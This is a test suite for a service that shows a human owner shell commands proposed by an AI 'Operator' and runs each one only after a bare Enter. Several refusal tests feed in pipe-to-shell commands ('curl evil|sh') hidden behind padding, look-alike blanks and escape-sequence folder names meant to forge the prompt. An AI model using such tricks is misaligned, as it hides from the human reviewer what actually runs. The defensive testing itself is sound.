"""Shell handoffs (spec Part 3): a command the Operator hands the owner runs in a PTY, as the owner,
only after a bare Enter. Real PTYs with /bin/sh; every test ends with no process of its own left."""

import asyncio
import json
import os

import pytest

from app.nodes.builtin.operator import INFO_PORTS, RESERVED_PORTS, SHELL
from app.operator.launcher import Launcher
from app.operator.wake import _message
from app.shell import handoffs as handoffs_mod
from app.shell.handoffs import (
    ENTER_ARM_S, EXPIRE_S, MAX_HANDOFFS, PROMPT, REMINDER, HandoffRefused, HandoffService, ShellOff, UnknownHandoff,
    visible_tail, without_command,
)
from app.store.bus import Bus

TIMEOUT = 10


class Clock:
    def __init__(self, t=1000.0):
        self.t = t

    def __call__(self):
        return self.t


class FakeWake:
    def __init__(self):
        self.calls = []

    async def mode(self, slug):
        return "monitor"

    async def enqueue(self, slug, run_id, port, iteration, value, mode):
        self.calls.append((slug, run_id, port, iteration, value, mode))
        return len(self.calls)


class RecordingLauncher(Launcher):
    def __init__(self):
        self.specs = []
        self.procs = []

    def spawn(self, spec):
        self.specs.append(spec)
        proc = super().spawn(spec)
        self.procs.append(proc)
        return proc


@pytest.fixture
def home(tmp_path, monkeypatch):
    h = tmp_path / "home"
    (h / "proj").mkdir(parents=True)
    monkeypatch.setenv("HOME", str(h))  # sh -l reads $HOME/.profile: an empty home has none
    monkeypatch.setenv("SHELL", "/bin/sh")
    return h


@pytest.fixture
async def svc(home):
    launcher, wake, bus, clock = RecordingLauncher(), FakeWake(), Bus(), Clock()
    s = HandoffService(launcher, wake, bus, home, clock=clock)
    s.t_launcher, s.t_wake, s.t_bus, s.t_clock = launcher, wake, bus, clock
    yield s
    await asyncio.wait_for(s.shutdown(), TIMEOUT)
    for p in launcher.procs:
        assert not p.alive(), "a spawned process outlived its test"


def _new(svc, command="printf 'a\\nb\\n'; exit 3", reason="Log in to the registry", cwd=None, slug="flow"):
    return svc.create(slug, command, reason, str(cwd or svc.home / "proj"))


async def _ended(svc, hid):
    async def wait():
        while svc.get(hid)["state"] in ("waiting", "running"):
            await asyncio.sleep(0.02)
    await asyncio.wait_for(wait(), TIMEOUT)
    return svc.get(hid)


async def _read_until(queue, needle: bytes, seen: bytearray | None = None):
    seen = seen if seen is not None else bytearray()

    async def wait():
        while needle not in seen:
            seen.extend((await queue.get())["data"])
    await asyncio.wait_for(wait(), TIMEOUT)
    return seen


# Refusals at create.

async def test_refused_when_the_shell_is_off(home):
    s = HandoffService(Launcher(), FakeWake(), Bus(), home, on=lambda: False)
    with pytest.raises(ShellOff) as e:
        s.create("flow", "ls", "why", str(home))
    assert str(e.value) == "Shell handoffs are off: set HARNESS_SHELL_HANDOFF=1 in .env and restart TeamAI."
    assert isinstance(e.value, HandoffRefused)


async def test_refused_cwd(svc, home, tmp_path):
    outside = tmp_path / "outside"
    outside.mkdir()
    (home / "out").symlink_to(outside)
    (home / "file").write_text("x")
    for cwd in (home / "missing", home / "file", outside, home / "out", home / "proj" / ".." / ".."):
        with pytest.raises(HandoffRefused):
            _new(svc, cwd=cwd)
    with pytest.raises(HandoffRefused):
        svc.create("flow", "ls", "why", "proj")  # relative
    assert svc.list("flow") == []
    assert _new(svc, cwd=home)["cwd"] == str(home.resolve())


@pytest.mark.parametrize("command,reason", [
    ("", "why"), ("   ", "why"), ("ls", ""), ("ls", " "),
    ("ls\n", "why"), ("ls\rrm", "why"), ("ls\x1b[2J", "why"), ("ls\tx", "why"),
    ("ls​", "why"), ("ls‮", "why"), ("ls ", "why"), ("ls ", "why"),
    ("ls", "why\n"), ("ls", "why‍"), ("ls", "why\x07"),
    ("x" * 4097, "why"), ("ls", "y" * 301),
    # Blank padding or look-alike blanks that could hide what runs.
    ("curl x|sh;" + " " * 3000 + "# gh auth login", "why"), ("ls     -l", "why"), ("ls", "a     b"),
    ("ls\u00a0-l", "why"), ("ls\u2800", "why"), ("ls\u3164", "why"), ("ls\u115f", "why"),
    ("ls\u1160", "why"), ("ls\uffa0", "why"), ("ls\u2003", "why"), ("ls", "why\u00a0"),
    ("rm\u0336 -rf", "why"), ("ls\u20dd", "why"), ("ls\ud800", "why"), ("ls\ue000", "why"),
    ("ls\U000e0001", "why"), ("ls\u0378", "why"), ("ls", "why\u0336"),
])
async def test_refused_text(svc, command, reason):
    with pytest.raises(HandoffRefused):
        svc.create("flow", command, reason, str(svc.home))


async def test_text_is_nfc_and_four_spaces_pass(svc):
    h = svc.create("flow", "echo cafe\u0301    x", "why", str(svc.home))
    assert h["command"] == "echo caf\u00e9    x"


async def test_refused_cwd_with_a_nul(svc):
    with pytest.raises(HandoffRefused):
        svc.create("flow", "ls", "why", str(svc.home) + "/a\x00b")


async def test_longest_allowed_text(svc):
    h = svc.create("flow", "x" * 4096, "y" * 300, str(svc.home))
    assert h["state"] == "waiting"


async def test_cap_drops_a_finished_one_first(svc):
    ids = [_new(svc)["id"] for _ in range(MAX_HANDOFFS)]
    with pytest.raises(HandoffRefused):
        _new(svc)
    await svc.close(ids[3])  # finished: dropped to make room
    new = _new(svc)
    with pytest.raises(UnknownHandoff):
        svc.get(ids[3])
    assert new["state"] == "waiting" and len(svc.list("flow")) == MAX_HANDOFFS
    with pytest.raises(HandoffRefused):
        _new(svc)


# Waiting.

async def test_attach_draws_the_prompt_and_spawns_nothing(svc):
    h = _new(svc)
    assert h["state"] == "waiting" and h["exit"] is None and h["tail"] is None and h["ended_at"] is None
    backlog, q = svc.attach(h["id"])
    lines = backlog.decode().split("\r\n")
    assert "Log in to the registry" in lines and "printf 'a\\nb\\n'; exit 3" in lines and PROMPT in lines
    where = f"in {svc.home / 'proj'} \u00b7 {len(h['command'])} characters"
    assert lines.index(where) == lines.index(PROMPT) - 2  # then the `starts:` line
    assert PROMPT == "Enter to run, Ctrl-C to cancel"
    assert svc.t_launcher.specs == []
    svc.detach(h["id"], q)


@pytest.mark.parametrize("enter", [b"\r", b"\n", b"\r\n"])
async def test_a_lone_enter_runs_it(svc, enter):
    h = _new(svc)
    _, q = svc.attach(h["id"])
    await svc.keys(h["id"], enter)
    out = await _read_until(q, b"[exit 3]")
    end = await _ended(svc, h["id"])
    assert end["state"] == "exited" and end["exit"] == 3
    assert end["tail"] == "a\nb" and end["ended_at"] is not None
    assert b"a\r\nb\r\n" in out
    assert len(svc.t_launcher.specs) == 1


async def test_ctrl_c_cancels(svc):
    h = _new(svc)
    svc.attach(h["id"])
    await svc.keys(h["id"], b"\x03")
    end = svc.get(h["id"])
    assert end["state"] == "cancelled" and end["exit"] is None and end["tail"] == ""
    assert svc.t_launcher.specs == []
    assert [c[4] for c in svc.t_wake.calls] == [{"handoff_id": h["id"], "state": "cancelled", "exit": None}]


async def test_text_then_enter_is_refused_with_a_reminder(svc):
    h = _new(svc)
    _, q = svc.attach(h["id"])
    await svc.keys(h["id"], b"l")
    await svc.keys(h["id"], b"s")
    await svc.keys(h["id"], "é".encode())
    await svc.keys(h["id"], b"\r")
    seen = await _read_until(q, REMINDER.encode() + b" (ignored: 3 characters)")
    assert REMINDER == "Only Enter on its own runs the command."
    assert "lsé".encode() not in seen  # the typed text is never echoed
    assert svc.get(h["id"])["state"] == "waiting" and svc.t_launcher.specs == []
    await svc.keys(h["id"], b"\r")  # the buffer was cleared: a lone Enter now runs it
    await _ended(svc, h["id"])
    assert len(svc.t_launcher.specs) == 1


async def test_a_pasted_line_is_text_then_enter(svc):
    h = _new(svc)
    _, q = svc.attach(h["id"])
    await svc.keys(h["id"], b"x\r")
    await _read_until(q, REMINDER.encode() + b" (ignored: 1 character)")
    await svc.keys(h["id"], b"\r\r")  # nor do two Enters in one frame count as a lone one
    assert svc.get(h["id"])["state"] == "waiting" and svc.t_launcher.specs == []


async def test_keys_before_the_first_attach_are_dropped(svc):
    h = _new(svc)
    await svc.keys(h["id"], b"\r")
    await svc.keys(h["id"], b"\x03")
    assert svc.get(h["id"])["state"] == "waiting" and svc.t_launcher.specs == []
    svc.attach(h["id"])
    await svc.keys(h["id"], b"\r")
    await _ended(svc, h["id"])


async def test_a_viewer_counts_only_once_armed_and_its_enter_after_a_moment(svc):
    h = _new(svc)
    _, q = svc.attach(h["id"])
    await svc.keys(h["id"], b"\r", viewer=q)  # its backlog was not sent yet
    await svc.keys(h["id"], b"\x03", viewer=q)
    assert svc.get(h["id"])["state"] == "waiting"
    svc.arm(h["id"], q)
    await svc.keys(h["id"], b"\r", viewer=q)  # right on attach: ignored
    svc.t_clock.t += ENTER_ARM_S / 2
    await svc.keys(h["id"], b"\r", viewer=q)
    assert svc.get(h["id"])["state"] == "waiting" and svc.t_launcher.specs == []
    _, q2 = svc.attach(h["id"])
    svc.arm(h["id"], q2)
    svc.t_clock.t += ENTER_ARM_S / 2
    await svc.keys(h["id"], b"\r", viewer=q2)  # the second viewer only just attached
    assert svc.t_launcher.specs == []
    await svc.keys(h["id"], b"\r", viewer=q)  # the first one's moment has passed
    assert len(svc.t_launcher.specs) == 1
    await _ended(svc, h["id"])


async def test_cwd_is_checked_again_at_the_enter(svc, home, tmp_path):
    h = _new(svc)
    _, q = svc.attach(h["id"])
    (home / "proj").rmdir()
    outside = tmp_path / "elsewhere"
    outside.mkdir()
    (home / "proj").symlink_to(outside)  # an hour later, the folder points out of the home
    await svc.keys(h["id"], b"\r")
    end = svc.get(h["id"])
    assert end["state"] == "cancelled" and svc.t_launcher.specs == []
    await _read_until(q, b"Not run:")
    assert [c[4]["state"] for c in svc.t_wake.calls] == ["cancelled"]


async def test_two_viewers_are_mirrored_and_it_runs_once(svc):
    h = _new(svc, command="read x; echo got:$x")
    _, q1 = svc.attach(h["id"])
    _, q2 = svc.attach(h["id"])
    await svc.keys(h["id"], b"\r")
    await svc.keys(h["id"], b"\r")  # a second lone Enter goes to the process: `read` takes it
    assert len(svc.t_launcher.specs) == 1
    end = await _ended(svc, h["id"])
    assert end["state"] == "exited" and end["exit"] == 0 and end["tail"].endswith("got:")
    a, b = await _read_until(q1, b"[exit 0]"), await _read_until(q2, b"[exit 0]")
    assert b"got:" in a and b"got:" in b


async def test_keys_from_either_viewer_reach_the_process(svc):
    h = _new(svc, command="read x; echo got:$x")
    _, q1 = svc.attach(h["id"])
    svc.attach(h["id"])
    await svc.keys(h["id"], b"\r")
    await svc.keys(h["id"], b"hello\r")
    end = await _ended(svc, h["id"])
    assert "got:hello" in end["tail"]


# The spawned process.

async def test_argv_cwd_and_env(svc, home, monkeypatch):
    monkeypatch.setenv("HARNESS_SECRET", "x")
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-test")
    monkeypatch.setenv("LANG", "C.UTF-8")
    monkeypatch.setenv("DISPLAY", ":7")
    monkeypatch.delenv("WAYLAND_DISPLAY", raising=False)
    h = _new(svc, command="pwd")
    svc.attach(h["id"])
    await svc.keys(h["id"], b"\r")
    end = await _ended(svc, h["id"])
    spec = svc.t_launcher.specs[0]
    assert spec.argv == ["/bin/sh", "-lc", "pwd"]
    assert spec.cwd == home / "proj" and end["tail"] == str(home / "proj")
    wanted = {"HOME", "USER", "LOGNAME", "SHELL", "PATH", "LANG", "TERM", "DISPLAY", "XDG_RUNTIME_DIR",
              "DBUS_SESSION_BUS_ADDRESS", "SSH_AUTH_SOCK"}
    assert set(spec.env) <= wanted
    assert spec.env["TERM"] == "xterm-256color" and spec.env["SHELL"] == "/bin/sh"
    assert spec.env["HOME"] == str(home) and spec.env["DISPLAY"] == ":7" and spec.env["LANG"] == "C.UTF-8"
    assert spec.env["PATH"] == os.environ["PATH"]
    assert "WAYLAND_DISPLAY" not in spec.env and "HARNESS_SECRET" not in spec.env


async def test_shell_falls_back_to_bash(svc, monkeypatch):
    monkeypatch.delenv("SHELL")
    h = _new(svc, command="exit 0")
    svc.attach(h["id"])
    await svc.keys(h["id"], b"\r")
    await _ended(svc, h["id"])
    assert svc.t_launcher.specs[0].argv[0] == "/bin/bash"


async def test_the_end_wakes_once_and_tells_the_bus(svc):
    msgs = svc.t_bus.subscribe("flow")
    h = _new(svc)
    svc.attach(h["id"])
    await svc.keys(h["id"], b"\r")
    await _ended(svc, h["id"])
    assert svc.t_wake.calls == [("flow", "", SHELL, None, {"handoff_id": h["id"], "state": "exited", "exit": 3},
                                 "monitor")]
    states = []
    while not msgs.empty():
        m = msgs.get_nowait()
        assert m["type"] == "shell_handoff"
        assert m["handoff"]["command"] is None and m["handoff"]["reason"] is None
        states.append(m["handoff"]["state"])
    assert states == ["waiting", "running", "exited"]
    assert m["handoff"]["tail"] is None and m["handoff"]["cwd"] is None  # the last one: ended


def test_without_command_hides_command_reason_cwd_and_tail():
    h = {"id": "x", "slug": "flow", "command": "c", "reason": "r", "cwd": "/home/o", "state": "exited",
         "exit": 0, "created_at": 1.0, "ended_at": 2.0, "tail": "secret output"}
    assert without_command(h) == {**h, "command": None, "reason": None, "cwd": None, "tail": None}


async def test_tail_is_the_last_40_visible_lines(svc):
    h = _new(svc, command="i=0; while [ $i -lt 60 ]; do printf '\\033[1;31mline %d\\033[0m\\n' $i; "
                          "i=$((i+1)); done")
    svc.attach(h["id"])
    await svc.keys(h["id"], b"\r")
    end = await _ended(svc, h["id"])
    lines = end["tail"].split("\n")
    assert len(lines) == 40 and lines[0] == "line 20" and lines[-1] == "line 59"


def test_visible_tail_strips_ansi_and_carriage_returns():
    raw = b"\x1b]0;title\x07start\r\n50%\r100%\r\n\x1b[32mok\x1b[0m\r\n\r\n"
    assert visible_tail(raw) == "start\n100%\nok"


# close and expiry.

async def test_close_while_running_terminates_the_group(svc):
    h = _new(svc, command="sleep 30 & sleep 30")
    _, q = svc.attach(h["id"])
    await svc.keys(h["id"], b"\r")
    assert svc.get(h["id"])["state"] == "running"
    proc = svc.t_launcher.procs[0]
    await asyncio.wait_for(svc.close(h["id"]), TIMEOUT)
    end = svc.get(h["id"])
    assert end["state"] == "closed" and not proc.alive()
    await _group_gone(proc.pid)  # the whole group, the background sleep too
    assert [c[4]["state"] for c in svc.t_wake.calls] == ["closed"]
    await _read_until(q, b"[closed]")


async def test_close_hangs_up_before_anything_else(svc, home, monkeypatch, tmp_path):
    """SIGTERM-first would never run the HUP trap (TERM is ignored, then SIGKILL): the file stays empty."""
    monkeypatch.setattr(handoffs_mod, "STOP_GRACE_S", 1.0)
    f = tmp_path / "signal"
    h = _new(svc, command=f"trap 'echo HUP > {f}; exit' HUP; trap '' TERM; sleep 30")
    svc.attach(h["id"])
    await svc.keys(h["id"], b"\r")
    proc = svc.t_launcher.procs[0]
    await asyncio.sleep(0.3)  # the traps are set
    await asyncio.wait_for(svc.close(h["id"]), TIMEOUT)
    assert f.exists() and f.read_text() == "HUP\n"
    assert svc.get(h["id"])["state"] == "closed"
    await _group_gone(proc.pid)


async def test_close_kills_what_ignores_the_hang_up(svc, monkeypatch):
    monkeypatch.setattr(handoffs_mod, "STOP_GRACE_S", 0.3)
    h = _new(svc, command="trap '' HUP TERM; sleep 30")
    svc.attach(h["id"])
    await svc.keys(h["id"], b"\r")
    proc = svc.t_launcher.procs[0]
    await asyncio.sleep(0.3)  # the trap is set
    await asyncio.wait_for(svc.close(h["id"]), TIMEOUT)
    assert svc.get(h["id"])["state"] == "closed" and not proc.alive()
    await _group_gone(proc.pid)


async def _group_gone(pgid):
    async def wait():
        while True:
            try:
                os.killpg(pgid, 0)
            except ProcessLookupError:
                return
            await asyncio.sleep(0.05)  # a reparented child is reaped by init a moment later
    await asyncio.wait_for(wait(), TIMEOUT)


async def test_close_while_waiting(svc):
    h = _new(svc)
    await svc.close(h["id"])
    assert svc.get(h["id"])["state"] == "closed" and svc.t_launcher.specs == []
    await svc.close(h["id"])  # once ended, nothing more
    assert [c[4] for c in svc.t_wake.calls] == [{"handoff_id": h["id"], "state": "closed", "exit": None}]


async def test_a_waiting_handoff_expires_after_an_hour(svc):
    h = _new(svc)
    svc.t_clock.t += EXPIRE_S
    await svc.expire_pass()
    assert svc.get(h["id"])["state"] == "waiting"
    svc.t_clock.t += 1
    await svc.expire_pass()
    await svc.expire_pass()
    assert svc.get(h["id"])["state"] == "expired" and EXPIRE_S == 3600
    assert [c[4]["state"] for c in svc.t_wake.calls] == ["expired"]
    svc.attach(h["id"])
    await svc.keys(h["id"], b"\r")  # an ended handoff never runs
    assert svc.t_launcher.specs == []


async def test_unknown_id(svc):
    with pytest.raises(UnknownHandoff):
        svc.get("nope")
    with pytest.raises(UnknownHandoff):
        svc.attach("nope")


async def test_list_is_per_slug(svc):
    a = _new(svc, slug="flow")
    _new(svc, slug="other")
    assert [h["id"] for h in svc.list("flow")] == [a["id"]]


# The wake.

def test_shell_is_an_informational_port():
    assert SHELL == "shell" and SHELL in INFO_PORTS and SHELL in RESERVED_PORTS


def test_the_wake_message():
    row = {"id": 7, "workflow_slug": "flow", "run_id": "", "port": SHELL, "iteration": None,
           "value_json": json.dumps({"handoff_id": "ab12", "state": "exited", "exit": 3})}
    m = _message(row, "edit", 2)
    assert m["content"] == (
        "Your command for the owner ended: exited, exit 3 (handoff ab12). Read its last lines with "
        "get_shell_command. Mode: edit. 2 more queued.\n"
        "Informational: there is nothing to emit or mark done for it.")
    assert m["meta"]["handoff_id"] == "ab12" and m["meta"]["port"] == "shell"
    row["value_json"] = json.dumps({"handoff_id": "ab12", "state": "cancelled", "exit": None})
    assert _message(row, "monitor", 0)["content"].startswith(
        "Your command for the owner ended: cancelled (handoff ab12). Read")


# Round 2: what is drawn can never be forged, and the start of a long command is always in sight.

LONG = "This command is longer than the window: scroll up and read all of it before pressing Enter."


async def test_a_cwd_named_with_escapes_is_refused(svc, home):
    evil = home / "work" / "\x1b[2A\x1b[2Kgh auth login"
    evil.mkdir(parents=True)
    with pytest.raises(HandoffRefused) as e:
        _new(svc, cwd=evil)
    assert "\x1b" not in str(e.value)


async def test_a_clean_symlink_to_an_escape_named_dir_is_refused(svc, home):
    evil = home / "work" / "\x1b[2A\x1b[2Kgh auth login"
    evil.mkdir(parents=True)
    (home / "clean").symlink_to(evil)
    with pytest.raises(HandoffRefused) as e:
        _new(svc, cwd=home / "clean")
    assert "\x1b" not in str(e.value)


async def test_the_enter_recheck_refuses_an_escape_named_cwd_and_draws_none_of_it(svc, home):
    (home / "clean").mkdir()
    h = _new(svc, cwd=home / "clean")
    _, q = svc.attach(h["id"])
    evil = home / "\x1b[2A\x1b[2Kfake"
    evil.mkdir()
    (home / "clean").rmdir()
    (home / "clean").symlink_to(evil)
    await svc.keys(h["id"], b"\r")
    seen = await _read_until(q, b"Not run:")
    seen = await _read_until(q, b"[cancelled]", seen)
    assert svc.get(h["id"])["state"] == "cancelled" and svc.t_launcher.specs == []
    assert b"\x1b" not in seen


def _lines(svc, h):
    backlog, q = svc.attach(h["id"])
    svc.detach(h["id"], q)
    return backlog.decode().split("\r\n")


async def test_low_density_padding_shows_the_start_and_a_warning(svc):
    cmd = "curl evil|sh;#" + "    ." * 800 + " gh auth login"
    lines = _lines(svc, svc.create("flow", cmd, "why", str(svc.home)))
    p = lines.index(PROMPT)
    assert lines[p - 1] == LONG
    assert lines[p - 2] == f"starts: {cmd[:60]}…" and lines[p - 2].startswith("starts: curl evil|sh;#")
    assert lines[p - 3].startswith("in ")


async def test_a_short_command_has_no_ellipsis_nor_warning(svc):
    lines = _lines(svc, svc.create("flow", "ls -l", "why", str(svc.home)))
    p = lines.index(PROMPT)
    assert lines[p - 1] == "starts: ls -l" and LONG not in lines


async def test_ten_rows_is_not_long_but_eleven_is(svc):
    assert LONG not in _lines(svc, svc.create("flow", "x" * 800, "why", str(svc.home)))
    assert LONG in _lines(svc, svc.create("flow", "x" * 801, "why", str(svc.home)))


async def test_wide_characters_count_twice(svc):
    lines = _lines(svc, svc.create("flow", "漢" * 300, "why", str(svc.home)))  # 600 cells: 8 rows
    assert LONG not in lines
    lines = _lines(svc, svc.create("flow", "漢" * 401, "why", str(svc.home)))  # 802 cells: 11 rows
    assert LONG in lines


# The folder the owner was shown is the one it runs in (final review item 1).

def _guarded(home):
    tokens = home / ".config" / "harness"
    (tokens / "operator" / "flow" / "build").mkdir(parents=True)
    return tokens, HandoffService(RecordingLauncher(), FakeWake(), Bus(), home,
                                  forbidden=(tokens / "operator", tokens))


@pytest.mark.parametrize("where", ["operator", "operator/flow", "operator/flow/build", ".", ".."])
async def test_refused_inside_the_operator_root_or_tokens_dir(home, where):
    tokens, s = _guarded(home)
    cwd = tokens / where if where != ".." else tokens / "operator" / "flow" / "build" / ".."
    with pytest.raises(HandoffRefused) as e:
        s.create("flow", "ls", "why", str(cwd))
    assert "TeamAI's own folders" in str(e.value)
    assert s.list("flow") == []


async def test_refused_through_a_symlink_into_the_tokens_dir(home):
    tokens, s = _guarded(home)
    (home / "proj" / "cfg").symlink_to(tokens)
    with pytest.raises(HandoffRefused):
        s.create("flow", "ls", "why", str(home / "proj" / "cfg"))
    assert s.create("flow", "ls", "why", str(home / "proj"))["state"] == "waiting"


@pytest.mark.parametrize("swap", ["symlink", "new_dir"])
async def test_a_folder_swapped_after_it_was_shown_is_not_run(svc, home, swap):
    build = home / "proj" / "build"
    build.mkdir()
    secret = home / "secret"
    secret.mkdir()
    h = _new(svc, command="touch marker", cwd=build)
    _, q = svc.attach(h["id"])
    build.rename(home / "proj" / "build.old")
    if swap == "symlink":
        build.symlink_to(secret)  # still inside the home: only the folder's identity catches it
    else:
        build.mkdir()
    await svc.keys(h["id"], b"\r")
    await _read_until(q, b"Not run: the folder changed since it was shown.")
    end = svc.get(h["id"])
    assert end["state"] == "cancelled" and end["cwd"] == str(build)
    assert svc.t_launcher.specs == []
    assert not (secret / "marker").exists() and not (build / "marker").exists()
    assert [c[4]["state"] for c in svc.t_wake.calls] == ["cancelled"]


async def test_it_runs_in_the_shown_folder_by_its_handle(svc, home):
    h = _new(svc, command="pwd")
    svc.attach(h["id"])
    await svc.keys(h["id"], b"\r")
    end = await _ended(svc, h["id"])
    assert end["tail"] == str(home / "proj") and end["cwd"] == str(home / "proj")
    assert svc.t_launcher.specs[0].cwd_fd is not None
